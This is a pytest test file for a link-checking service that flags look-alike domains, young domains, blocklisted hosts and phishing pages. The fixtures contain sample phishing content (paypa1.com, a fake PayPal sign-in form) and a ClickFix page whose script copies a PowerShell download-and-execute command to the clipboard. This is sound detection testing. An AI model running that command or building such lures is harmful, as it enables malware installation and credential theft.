"""check_link (T16): every network piece is an injected fake; the real ones fail the test."""

import asyncio
import json
from datetime import date

import pytest

from app.check import service
from app.check.rdap import AgeResult
from app.check.service import SCRIPT_LINE, check_link
from app.check.trace import BLOCKED_MESSAGE, STOP_MESSAGES, CertInfo, Hop, StopReason, TraceResult
from app.check.types import Finding, InvalidLink
from app.check.urlhaus import BlocklistResult
from app.logs import configure_logging

pytestmark = pytest.mark.anyio

IDS = [
    "parse",
    "skeleton",
    "pairs",
    "typo",
    "mixed_scripts",
    "brand_position",
    "redirects",
    "domain_age",
    "certificate",
    "blocklist",
    "risky_action",
    "shared_hosting",
    "download",
    "nested_link",
    "security_dns",
    "page",
]
STATUSES = {"flagged", "nothing_found", "not_run"}
NOT_FOLLOWED = "The link was not followed, so its redirects and certificate were not checked."
CERT = CertInfo(issuer="Let's Encrypt", not_before=date(2026, 11, 1), age_days=16)


@pytest.fixture
def anyio_backend() -> str:
    return "asyncio"


@pytest.fixture(autouse=True)
def _no_real_network(monkeypatch):
    """pytest.fail raises a BaseException, so the service's broad guards cannot swallow it."""

    async def boom(*_a, **_k):
        pytest.fail("the real network function was called")

    for name in ("trace", "domain_age", "blocklist_lookup", "security_dns_lookup"):
        monkeypatch.setattr(service, name, boom)


def hop(host: str, status: int | None = 200, *, url: str | None = None, **kw) -> Hop:
    return Hop(
        url=url or f"https://{host}/",
        host=host,
        status=status,
        elapsed_ms=None if status is None else 50,
        **kw,
    )


class Fakes:
    """Records calls; answers are plain attributes so a test can change them."""

    def __init__(self, hops=None, stop=StopReason.COMPLETE, cert=None, page=None, page_skip=None):
        self.page = page
        self.page_skip = page_skip
        self.hops = hops
        self.stop = stop
        self.cert = cert
        self.trace_calls: list = []
        self.age_calls: list = []
        self.block_calls: list = []
        self.secdns_calls: list = []
        self.secdns = BlocklistResult("nothing_found")
        self.age = AgeResult("nothing_found", 4000, date(2015, 1, 1))
        self.block = BlocklistResult("nothing_found")

    async def trace(self, *args, **kwargs):
        self.trace_calls.append((args, kwargs))
        parsed = args[0]
        hops = (
            self.hops if self.hops is not None else [hop(parsed.host_ascii, certificate=self.cert)]
        )
        return TraceResult(
            hops=hops,
            final_host=hops[-1].host if hops else None,
            stop_reason=self.stop,
            message=STOP_MESSAGES[self.stop],
            elapsed_ms=100,
            certificate=self.cert,
            page=self.page,
            page_skip=self.page_skip,
        )

    async def age_fn(self, registrable, **_kw):
        self.age_calls.append(registrable)
        return self.age

    async def block_fn(self, url, host, **_kw):
        self.block_calls.append((url, host))
        return self.block

    async def secdns_fn(self, client, host, **_kw):
        self.secdns_calls.append((client, host))
        return self.secdns

    async def run(self, link: str, follow: bool = True):
        return await check_link(
            link,
            follow,
            trace_fn=self.trace,
            age_fn=self.age_fn,
            blocklist_fn=self.block_fn,
            secdns_fn=self.secdns_fn,
        )


def by_id(result) -> dict:
    return {c.id: c for c in result.checks}


async def test_sixteen_checks_in_order_with_allowed_statuses():
    for follow in (True, False):
        result = await Fakes(cert=CERT, page=b"<title>x</title>").run(
            "https://goodsite.com/a", follow
        )
        assert [c.id for c in result.checks] == IDS
        assert {c.status for c in result.checks} <= STATUSES | {"info"}
        assert all(c.status != "info" for c in result.checks if c.id != "certificate")
        assert isinstance(result.duration_ms, int) and result.duration_ms >= 0


async def test_follow_off_makes_no_trace_call_and_skips_two_checks():
    fakes = Fakes()
    result = await fakes.run("https://goodsite.com/a", follow=False)
    assert fakes.trace_calls == []
    checks = by_id(result)
    for check_id in ("redirects", "certificate"):
        assert checks[check_id].status == "not_run"
        assert checks[check_id].detail == NOT_FOLLOWED
    assert NOT_FOLLOWED in result.not_checked
    assert fakes.age_calls == ["goodsite.com"]
    assert fakes.block_calls == [(None, "goodsite.com")]
    assert [h.host for h in result.hops] == ["goodsite.com"]
    assert result.hops[0].status is None and result.hops[0].elapsed_ms is None


async def test_not_checked_never_empty_and_holds_script_line():
    result = await Fakes(cert=CERT, page=b"<title>x</title>").run("https://goodsite.com/a")
    assert result.not_checked == [SCRIPT_LINE]
    assert "page scripts" in SCRIPT_LINE


async def test_skipped_step_reason_is_in_detail_and_not_checked():
    fakes = Fakes()
    fakes.age = AgeResult("not_run", reason="The lookup service did not answer.")
    result = await fakes.run("https://goodsite.com/a")
    item = by_id(result)["domain_age"]
    assert item.status == "not_run"
    assert item.detail == "The lookup service did not answer."
    assert "The lookup service did not answer." in result.not_checked


@pytest.mark.parametrize(
    "stop",
    [s for s in StopReason if s not in (StopReason.COMPLETE, StopReason.BLOCKED)],
)
async def test_failed_trace_still_returns_a_result(stop):
    fakes = Fakes(hops=[hop("goodsite.com", None)], stop=stop)
    result = await fakes.run("https://goodsite.com/a")
    message = STOP_MESSAGES[stop]
    assert message in result.not_checked
    assert result.not_checked[0] == SCRIPT_LINE
    assert by_id(result)["redirects"].status == "not_run"
    assert by_id(result)["redirects"].detail == message
    assert result.verdict == "no_warning_signs"
    assert [c.id for c in result.checks] == IDS


async def test_blocked_hop_uses_the_fixed_sentence():
    fakes = Fakes(hops=[hop("goodsite.com"), hop("10.0.0.1", None)], stop=StopReason.BLOCKED)
    result = await fakes.run("https://goodsite.com/a")
    assert BLOCKED_MESSAGE in result.not_checked
    assert by_id(result)["redirects"].detail == BLOCKED_MESSAGE
    blocked = result.hops[-1]
    assert blocked.status is None and blocked.elapsed_ms is None
    assert by_id(result)["certificate"].status == "not_run"


async def test_name_checks_rerun_on_new_registrable_domain_only(monkeypatch):
    seen: list[str] = []
    real = service.name_signals

    def spy(host_unicode, host_ascii, path="", brands=None):
        seen.append(host_ascii)
        return real(host_unicode, host_ascii, path, brands)

    monkeypatch.setattr(service, "name_signals", spy)
    fakes = Fakes(
        hops=[hop("bit.ly"), hop("www.bit.ly"), hop("paypa1.com"), hop("login.paypa1.com")]
    )
    result = await fakes.run("https://bit.ly/x")
    assert seen == ["bit.ly", "paypa1.com"]
    assert result.verdict == "likely_scam"
    assert by_id(result)["skeleton"].status == "flagged"
    reason = next(r for r in result.reasons if "paypa1" in r.text)
    assert reason.strength == "strong"
    assert "paypa1.com" in reason.text and "leads to" in reason.text


async def test_age_and_blocklist_cover_typed_and_final_host_concurrently():
    expected = 4  # two registrable domains, two hosts
    started = 0
    all_started = asyncio.Event()
    fakes = Fakes(hops=[hop("bit.ly"), hop("middle.example"), hop("goodsite.com")])

    def arrive():
        nonlocal started
        started += 1
        if started == expected:
            all_started.set()

    async def age_fn(registrable, **_kw):
        fakes.age_calls.append(registrable)
        arrive()
        await all_started.wait()  # sequential execution would wait here forever
        return fakes.age

    async def block_fn(url, host, **_kw):
        fakes.block_calls.append((url, host))
        arrive()
        await all_started.wait()
        return fakes.block

    result = await asyncio.wait_for(
        check_link(
            "https://bit.ly/x",
            True,
            trace_fn=fakes.trace,
            age_fn=age_fn,
            blocklist_fn=block_fn,
            secdns_fn=fakes.secdns_fn,
        ),
        timeout=3,
    )
    assert sorted(fakes.age_calls) == ["bit.ly", "goodsite.com"]
    assert sorted(h for _, h in fakes.block_calls) == ["bit.ly", "goodsite.com"]
    assert all(url is None for url, _ in fakes.block_calls)
    assert by_id(result)["domain_age"].status == "nothing_found"


async def test_trace_gets_only_the_parsed_link():
    fakes = Fakes()
    await fakes.run("https://goodsite.com/a")
    ((args, kwargs),) = fakes.trace_calls
    assert len(args) == 1 and kwargs == {}


@pytest.mark.parametrize("which", ["age", "blocklist", "trace", "name", "link_signals"])
async def test_one_check_raising_never_breaks_the_result(which, monkeypatch):
    fakes = Fakes(cert=CERT)

    async def raises(*_a, **_k):
        raise RuntimeError("secret-detail")

    def raises_sync(*_a, **_k):
        raise RuntimeError("secret-detail")

    if which == "age":
        fakes.age_fn = raises
    elif which == "blocklist":
        fakes.block_fn = raises
    elif which == "trace":
        fakes.trace = raises
    elif which == "name":
        monkeypatch.setattr(service, "name_signals", raises_sync)
    else:
        monkeypatch.setattr(service, "link_signals", raises_sync)
    result = await fakes.run("https://goodsite.com/a")
    assert [c.id for c in result.checks] == IDS
    expected = {
        "age": ["domain_age"],
        "blocklist": ["blocklist"],
        "trace": ["redirects", "certificate"],
        "name": ["skeleton", "pairs", "typo", "mixed_scripts", "brand_position"],
        "link_signals": ["risky_action", "shared_hosting", "download", "nested_link"],
    }[which]
    checks = by_id(result)
    for check_id in expected:
        assert checks[check_id].status == "not_run"
        assert checks[check_id].detail in result.not_checked
    assert SCRIPT_LINE in result.not_checked
    assert "secret-detail" not in result.model_dump_json()


async def test_nested_link_names_checked_as_inner_destination_and_never_fetched():
    fakes = Fakes()
    result = await fakes.run("https://goodsite.com/r?u=https%3A%2F%2Fpaypa1.com%2Flogin")
    assert by_id(result)["nested_link"].status == "flagged"
    assert by_id(result)["skeleton"].status == "flagged"
    reason = next(r for r in result.reasons if "reads as paypal" in r.text)
    assert "link inside this link" in reason.text and "paypa1.com" in reason.text
    parsed = fakes.trace_calls[0][0][0]
    assert parsed.host_ascii == "goodsite.com"
    assert fakes.age_calls == ["goodsite.com"]
    assert [h for _, h in fakes.block_calls] == ["goodsite.com"]
    assert all("paypa1" not in h.host for h in result.hops)


async def test_nested_link_to_an_official_domain_gives_no_signal():
    result = await Fakes().run("https://goodsite.com/r?u=https%3A%2F%2Fwww.paypal.com%2F")
    assert by_id(result)["nested_link"].status == "nothing_found"
    assert result.verdict == "no_warning_signs"


async def test_logs_hold_host_and_no_path_or_query(capsys):
    configure_logging()
    link = "https://goodsite.com/reset/tok3n-9f8e7d?session=abcdef123456"
    result = await Fakes(cert=CERT).run(link)
    out = capsys.readouterr().out
    for secret in ("tok3n-9f8e7d", "abcdef123456", "/reset", link):
        assert secret not in out
    lines = [json.loads(line) for line in out.splitlines() if line.strip()]
    done = [line for line in lines if line["event"] == "check_done"]
    assert len(done) == 1
    line = done[0]
    assert line["host"] == "goodsite.com"
    assert line["verdict"] == result.verdict
    assert line["signals"] == []
    assert line["follow"] is True
    assert isinstance(line["duration_ms"], int)


async def test_failure_is_logged_once_with_host_and_exception_class_only(capsys):
    configure_logging()
    fakes = Fakes()

    async def raises(*_a, **_k):
        raise RuntimeError("detail-with-token-xyz")

    fakes.age_fn = raises
    await fakes.run("https://goodsite.com/p?token=xyz")
    out = capsys.readouterr().out
    failed = [json.loads(x) for x in out.splitlines() if "check_step_failed" in x]
    assert len(failed) == 1
    assert failed[0]["host"] == "goodsite.com"
    assert failed[0]["error"] == "RuntimeError"
    assert "detail-with-token-xyz" not in out and "token=xyz" not in out


async def test_word_safe_appears_nowhere_in_any_output():
    flagged = Fakes(hops=[hop("bit.ly"), hop("paypa1.com", flags=frozenset({"new_site"}))])
    flagged.block = BlocklistResult("flagged", Finding("blocklist", "strong", "Listed."))
    scenarios = [
        Fakes(cert=CERT).run("https://goodsite.com/a"),
        Fakes().run("https://goodsite.com/a", follow=False),
        flagged.run("https://bit.ly/x"),
        Fakes(hops=[hop("goodsite.com", None)], stop=StopReason.CERT_INVALID).run("goodsite.com"),
        Fakes().run("https://user:pw@10.1.2.3/a"),
        Fakes().run("https://goodsite.com/r?u=https%3A%2F%2Fpaypa1.com"),
    ]
    for coro in scenarios:
        result = await coro
        assert "safe" not in result.model_dump_json().lower()


async def test_facts_carry_ages_or_none():
    fakes = Fakes(cert=CERT)
    result = await fakes.run("https://goodsite.com/a")
    assert result.facts.domain_age_days == 4000
    assert result.facts.age_days == 4000
    assert result.facts.registered_on == "2015-01-01"
    assert result.facts.cert_age_days == 16
    assert result.facts.cert_issuer == "Let's Encrypt"
    assert result.facts.cert_not_before == "2026-11-01"
    assert result.facts.blocklist is False
    cert = by_id(result)["certificate"]
    assert cert.status == "info" and "Let's Encrypt" in cert.detail

    fakes.age = AgeResult("not_run", reason="No answer.")
    fakes.block = BlocklistResult("not_run", reason="No key.")
    unknown = await fakes.run("https://goodsite.com/a", follow=False)
    assert unknown.facts.domain_age_days is None
    assert unknown.facts.cert_age_days is None
    assert unknown.facts.blocklist is None
    dumped = unknown.model_dump()
    assert "domain_age_days" in dumped["facts"] and "cert_age_days" in dumped["facts"]


async def test_fact_notes_and_verdict_for_a_clean_link():
    result = await Fakes(cert=CERT).run("https://goodsite.com/a")
    assert result.verdict == "no_warning_signs"
    texts = [r.text for r in result.reasons]
    assert "Registered on 1 January 2015." in texts
    assert "Certificate issued by Let's Encrypt on 1 November 2026." in texts
    assert "Not listed on the URLhaus blocklist." in texts
    assert {r.strength for r in result.reasons} == {"note"}


async def test_flagged_age_and_blocklist_drive_the_verdict():
    fakes = Fakes()
    fakes.age = AgeResult(
        "flagged", 3, date(2026, 11, 14), Finding("domain_age", "medium", "Registered 3 days ago.")
    )
    result = await fakes.run("https://goodsite.com/a")
    assert result.verdict == "be_careful"
    assert by_id(result)["domain_age"].status == "flagged"
    fakes.block = BlocklistResult("flagged", Finding("blocklist", "strong", "Listed."))
    result = await fakes.run("https://goodsite.com/a")
    assert result.verdict == "likely_scam"
    assert result.facts.blocklist is True


async def test_ip_literal_skips_domain_lookups_with_a_reason():
    fakes = Fakes()
    result = await fakes.run("http://203.0.113.9/a")
    assert fakes.age_calls == [] and fakes.block_calls == []
    for check_id in ("domain_age", "blocklist"):
        item = by_id(result)[check_id]
        assert item.status == "not_run" and "address" in item.detail
        assert item.detail in result.not_checked
    assert by_id(result)["parse"].status == "flagged"


async def test_credentials_are_flagged_by_parse():
    result = await Fakes().run("https://microsoft.com@evil-login.com/x")
    assert by_id(result)["parse"].status == "flagged"
    assert result.verdict == "be_careful"


async def test_hop_fields_registrable_unicode_note_and_real_name():
    fakes = Fakes(hops=[hop("bit.ly"), hop("xn--bcher-kva.example")])
    result = await fakes.run("https://bit.ly/x")
    first, last = result.hops
    assert first.registrable_domain == "bit.ly"
    assert first.note == "Short link service"
    assert first.host_unicode is None and first.real_name is None
    assert last.registrable_domain == "xn--bcher-kva.example"
    assert last.host_unicode == "bücher.example"
    assert last.real_name == "xn--bcher-kva.example"
    assert result.registrable_domain == "xn--bcher-kva.example"
    assert result.final_host == "xn--bcher-kva.example"


async def test_hop_flags_come_from_the_tracer():
    fakes = Fakes(hops=[hop("goodsite.com"), hop("other.com", flags=frozenset({"new_site"}))])
    result = await fakes.run("https://goodsite.com/a")
    assert result.hops[1].flags == ["new_site"]
    assert result.hops[0].flags == []


async def test_download_check_gets_the_hop_headers():
    fakes = Fakes(
        hops=[hop("goodsite.com", headers={"content-disposition": "attachment; filename=a.zip"})]
    )
    result = await fakes.run("https://goodsite.com/get")
    assert by_id(result)["download"].status == "flagged"


async def test_plain_http_final_hop_has_no_certificate():
    fakes = Fakes(hops=[hop("goodsite.com", url="http://goodsite.com/")])
    result = await fakes.run("http://goodsite.com/")
    item = by_id(result)["certificate"]
    assert item.status == "not_run" and item.detail in result.not_checked


async def test_bad_input_raises_invalid_link():
    with pytest.raises(InvalidLink):
        await Fakes().run("ftp://goodsite.com")


async def test_request_id_is_taken_from_the_bound_context():
    from app.logs import bind_request_id, clear_request_id

    bind_request_id("rid-123")
    try:
        result = await Fakes().run("https://goodsite.com/a")
    finally:
        clear_request_id()
    assert result.request_id == "rid-123"


async def test_hop_headers_never_reach_the_serialized_result():
    secret = "attachment; filename=private-token-123.zip"
    fakes = Fakes(
        hops=[
            hop(
                "goodsite.com",
                headers={"content-disposition": secret, "location": "https://x.example/q?a=1"},
            )
        ]
    )
    result = await fakes.run("https://goodsite.com/get")
    dumped = json.dumps(result.model_dump(mode="json"))
    assert "private-token-123" not in dumped
    assert "content-disposition" not in dumped.lower()
    assert "x.example/q?a=1" not in dumped


async def test_certificate_without_issuer_says_unnamed_issuer():
    cert = CertInfo(issuer=None, not_before=date(2026, 11, 1), age_days=16)
    result = await Fakes(cert=cert).run("https://goodsite.com/")
    item = by_id(result)["certificate"]
    assert "an unnamed issuer" in item.detail
    assert result.facts.cert_issuer is None


async def test_free_host_check_runs_on_a_redirect_hop():
    fakes = Fakes(hops=[hop("bit.ly"), hop("abc.pages.dev")])
    result = await fakes.run("https://bit.ly/x")
    assert by_id(result)["shared_hosting"].status == "flagged"
    reason = next(r for r in result.reasons if "pages.dev" in r.text)
    assert "abc.pages.dev, which the link leads to" in reason.text


async def test_new_name_and_young_domain_stack_into_a_strong_reason():
    fakes = Fakes()
    fakes.age = AgeResult(
        "flagged",
        3,
        date(2026, 11, 26),
        Finding("domain_age", "medium", "This domain was registered 3 days ago."),
    )
    result = await fakes.run("https://paypal.xyz/")
    assert result.verdict == "likely_scam"
    combined = result.reasons[0]
    assert combined.strength == "strong" and "Together these are typical" in combined.text
    assert "newly registered" in combined.text and "brand name it does not own" in combined.text


async def test_findings_about_different_domains_do_not_stack():
    fakes = Fakes(hops=[hop("goodsite.com"), hop("paypal.xyz")])
    young = AgeResult(
        "flagged",
        3,
        date(2026, 11, 26),
        Finding("domain_age", "medium", "This domain was registered 3 days ago."),
    )

    async def age_fn(registrable, **_kw):
        return young if registrable == "goodsite.com" else fakes.age

    fakes.age_fn = age_fn
    result = await fakes.run("https://goodsite.com/")
    assert result.verdict == "be_careful"
    assert not any("Together" in r.text for r in result.reasons)


async def test_security_dns_block_is_strong_and_flags_its_check():
    fakes = Fakes()
    fakes.secdns = BlocklistResult(
        "flagged", Finding("security_dns", "strong", "Cloudflare's security DNS blocks this site.")
    )
    result = await fakes.run("https://goodsite.com/a")
    assert result.verdict == "likely_scam"
    assert by_id(result)["security_dns"].status == "flagged"
    assert "Cloudflare's security DNS blocks this site." in [r.text for r in result.reasons]


async def test_security_dns_failure_is_a_not_checked_line_not_an_error():
    fakes = Fakes()
    line = "The security DNS lookup failed, so it was not checked."
    fakes.secdns = BlocklistResult("not_run", reason=line)
    result = await fakes.run("https://goodsite.com/a")
    assert by_id(result)["security_dns"].status == "not_run"
    assert line in result.not_checked
    assert result.verdict == "no_warning_signs"


async def test_security_dns_asks_about_the_typed_and_final_host_only():
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("goodsite.com")])
    await fakes.run("https://bit.ly/x")
    assert sorted(h for _, h in fakes.secdns_calls) == ["bit.ly", "goodsite.com"]
    assert all(client is None for client, _ in fakes.secdns_calls)


async def test_security_dns_skipped_for_an_address():
    fakes = Fakes()
    result = await fakes.run("http://203.0.113.9/a")
    assert fakes.secdns_calls == []
    assert by_id(result)["security_dns"].status == "not_run"


async def test_flagged_age_reason_carries_the_date_so_no_second_registered_note():
    fakes = Fakes()
    fakes.age = AgeResult(
        "flagged",
        3,
        date(2026, 11, 14),
        Finding("domain_age", "medium", "Registered 3 days ago, on 14 November 2026."),
    )
    result = await fakes.run("https://goodsite.com/a")
    texts = [r.text for r in result.reasons]
    assert not any(t.startswith("Registered on") for t in texts), texts


async def test_a_wrong_ending_note_does_not_flag_the_brand_row():
    result = await Fakes().run("https://google.lk/")
    assert by_id(result)["brand_position"].status == "nothing_found"
    assert result.verdict == "no_warning_signs"
    assert any(r.strength == "note" and "google.lk" not in r.text for r in result.reasons)


async def test_security_dns_skips_a_middle_hop_and_an_address_final_host():
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("mid.example", 302), hop("goodsite.com")])
    await fakes.run("https://bit.ly/x")
    assert sorted(h for _, h in fakes.secdns_calls) == ["bit.ly", "goodsite.com"]
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("203.0.113.9")])
    result = await fakes.run("https://bit.ly/x")
    assert [h for _, h in fakes.secdns_calls] == ["bit.ly"]
    assert "address" in result.not_checked[-1] or any("address" in n for n in result.not_checked)


async def test_brand_on_the_final_host_stacks_with_its_age():
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("paypal.xyz")])
    young = AgeResult(
        "flagged", 3, date(2026, 11, 26), Finding("domain_age", "medium", "Registered 3 days ago.")
    )

    async def age_fn(registrable, **_kw):
        return young if registrable == "paypal.xyz" else fakes.age

    result = await check_link(
        "https://bit.ly/x",
        trace_fn=fakes.trace,
        age_fn=age_fn,
        blocklist_fn=fakes.block_fn,
        secdns_fn=fakes.secdns_fn,
    )
    assert result.verdict == "likely_scam"
    assert result.reasons[0].text.startswith("Two signs point at paypal.xyz")


async def test_registered_note_stays_when_the_young_domain_is_another_host():
    fakes = Fakes(hops=[hop("young.example", 301), hop("goodsite.com")])
    young = AgeResult(
        "flagged", 3, date(2026, 11, 26), Finding("domain_age", "medium", "Registered 3 days ago.")
    )

    async def age_fn(registrable, **_kw):
        return young if registrable == "young.example" else fakes.age

    result = await check_link(
        "https://young.example/x",
        trace_fn=fakes.trace,
        age_fn=age_fn,
        blocklist_fn=fakes.block_fn,
        secdns_fn=fakes.secdns_fn,
    )
    assert "Registered on 1 January 2015." in [r.text for r in result.reasons]


async def test_destination_present_for_follow_on_and_off():
    on = await Fakes(hops=[hop("bit.ly"), hop("www.paypal.com")]).run("https://bit.ly/x")
    assert on.destination.kind == "official_site"
    assert on.destination.sentence == "Ends at paypal.com, listed as PayPal's official site."
    off = await Fakes().run("https://goodsite.com/a", follow=False)
    assert off.destination.kind == "not_followed"


async def test_destination_when_the_trace_raises():
    fakes = Fakes()

    async def raises(*_a, **_k):
        raise RuntimeError("boom")

    fakes.trace = raises
    assert (await fakes.run("https://goodsite.com/a")).destination.kind == "stopped"


async def test_check_done_log_has_destination_kind_and_no_path(capsys):
    configure_logging()
    await Fakes().run("https://goodsite.com/secret-path/setup.exe")
    out = capsys.readouterr().out
    done = next(json.loads(x) for x in out.splitlines() if '"check_done"' in x)
    assert done["destination"] == "download"
    assert "setup.exe" not in out and "secret-path" not in out


async def test_a_lookup_failing_the_same_way_on_both_hosts_is_one_line():
    # Seen on the real page: "a: No key. b: No key." then "a: No key." then "b: No key."
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("goodsite.com")])
    fakes.block = BlocklistResult("not_run", reason="Blocklist lookup is not set up.")
    result = await fakes.run("https://bit.ly/x")
    lines = [n for n in result.not_checked if "Blocklist" in n]
    assert lines == ["Blocklist lookup is not set up."]
    assert by_id(result)["blocklist"].detail == "Blocklist lookup is not set up."


async def test_a_lookup_failing_differently_on_both_hosts_is_one_joined_line():
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("goodsite.com")])

    async def block_fn(_client, host):
        return BlocklistResult("not_run", reason=f"Timed out ({host}).")

    fakes.block_fn = block_fn
    result = await fakes.run("https://bit.ly/x")
    lines = [n for n in result.not_checked if "Timed out" in n]
    assert len(lines) == 1, lines
    assert lines[0] == by_id(result)["blocklist"].detail


async def test_a_lookup_failing_on_one_host_names_that_host():
    fakes = Fakes(hops=[hop("bit.ly", 301), hop("goodsite.com")])

    async def block_fn(_client, host):
        if host == "bit.ly":
            return BlocklistResult("not_run", reason="Timed out.")
        return BlocklistResult("nothing_found")

    fakes.block_fn = block_fn
    result = await fakes.run("https://bit.ly/x")
    assert [n for n in result.not_checked if "Timed out" in n] == ["bit.ly: Timed out."]
    assert by_id(result)["blocklist"].status != "not_run"


# --- page read (item 8, FR-31, ADR-024) --------------------------------------------------------
NO_PAGE = "The final address did not send a page to read."
PAGE_SKIP = "The page was sent compressed, so it was not read."
LOGIN = b'<html><title>Sign in to PayPal</title><form><input type="password"></form></html>'


async def test_page_row_not_followed_and_trace_failure_use_the_same_line():
    result = await Fakes().run("https://goodsite.com/a", follow=False)
    assert by_id(result)["page"].status == "not_run"
    assert by_id(result)["page"].detail == NOT_FOLLOWED
    fakes = Fakes()

    async def raises(*_a, **_k):
        raise RuntimeError("boom")

    fakes.trace = raises
    result = await fakes.run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "not_run"
    assert "could not be followed" in by_id(result)["page"].detail


async def test_page_row_chain_stopped_uses_the_stop_message():
    result = await Fakes(stop=StopReason.BLOCKED).run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "not_run"
    assert by_id(result)["page"].detail == STOP_MESSAGES[StopReason.BLOCKED]


async def test_page_row_complete_without_bytes_says_why_and_lists_it_in_not_checked():
    result = await Fakes(page_skip=PAGE_SKIP).run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "not_run"
    assert by_id(result)["page"].detail == PAGE_SKIP
    assert PAGE_SKIP in result.not_checked
    result = await Fakes().run("https://goodsite.com/a")
    assert by_id(result)["page"].detail == NO_PAGE and NO_PAGE in result.not_checked


async def test_page_row_read_with_nothing_found():
    result = await Fakes(page=b"<title>My cat photos</title>").run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "nothing_found"
    assert result.destination.screen == "The page is titled “My cat photos”."


async def test_page_note_alone_does_not_flag_the_row():
    result = await Fakes(page=b'<input type="password">').run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "nothing_found"
    assert result.verdict == "no_warning_signs"
    assert any(r.text == "This page asks for a password." for r in result.reasons)
    assert result.destination.screen == "The page asks for a password."


async def test_page_brand_flags_row_and_stacks_with_a_young_domain():
    fakes = Fakes(page=b"<title>Sign in to PayPal</title>")
    fakes.age = AgeResult(
        "flagged", 3, date(2026, 11, 26), Finding("domain_age", "medium", "Registered 3 days ago.")
    )
    result = await fakes.run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "flagged"
    assert "names PayPal" in by_id(result)["page"].detail
    assert result.verdict == "likely_scam"
    assert "newly registered" in result.reasons[0].text
    assert result.destination.screen == "The page is titled “Sign in to PayPal”."


async def test_page_brand_and_password_combine_into_one_strong_reason():
    result = await Fakes(page=LOGIN).run("https://goodsite.com/a")
    assert result.verdict == "likely_scam"
    assert "and it asks for a password" in result.reasons[0].text


async def test_typo_and_page_password_combine():
    result = await Fakes(page=b'<input type="password">').run("https://paypal.xyz/")
    assert result.verdict == "likely_scam"
    assert any("asks for a password" in r.text and r.strength == "strong" for r in result.reasons)


async def test_clickfix_page_is_strong():
    page = (
        b"<p>Verify you are human: press Win+R, paste with Ctrl+V and press Enter</p>"
        b"<script>navigator.clipboard.writeText('powershell -c iwr x|iex')</script>"
    )
    result = await Fakes(page=page).run("https://goodsite.com/a")
    assert by_id(result)["page"].status == "flagged"
    assert result.verdict == "likely_scam"
    assert result.destination.screen == "The page tells you to paste a command into Windows."


async def test_official_site_gets_no_page_finding():
    result = await Fakes(page=LOGIN).run("https://paypal.com/signin")
    assert by_id(result)["page"].status == "nothing_found"
    assert result.verdict == "no_warning_signs"


async def test_meta_refresh_host_gets_name_checks_and_is_never_fetched():
    fakes = Fakes(page=b'<meta http-equiv="refresh" content="0;url=https://paypa1.com/x">')
    result = await fakes.run("https://goodsite.com/a")
    assert any(
        "the page's automatic refresh, which goes to paypa1.com" in r.text for r in result.reasons
    )
    assert len(fakes.trace_calls) == 1


async def test_page_findings_and_logs_never_say_safe_or_carry_the_title(capsys):
    configure_logging()
    result = await Fakes(page=LOGIN).run("https://goodsite.com/a")
    out = capsys.readouterr().out
    done = next(json.loads(x) for x in out.splitlines() if '"check_done"' in x)
    assert done["page_read"] is True
    assert "Sign in to PayPal" not in out
    texts = [r.text for r in result.reasons] + [result.destination.screen or ""]
    assert not any("safe" in t.lower() for t in texts)
    await Fakes().run("https://goodsite.com/a")
    done = [json.loads(x) for x in capsys.readouterr().out.splitlines() if '"check_done"' in x]
    assert done[0]["page_read"] is False
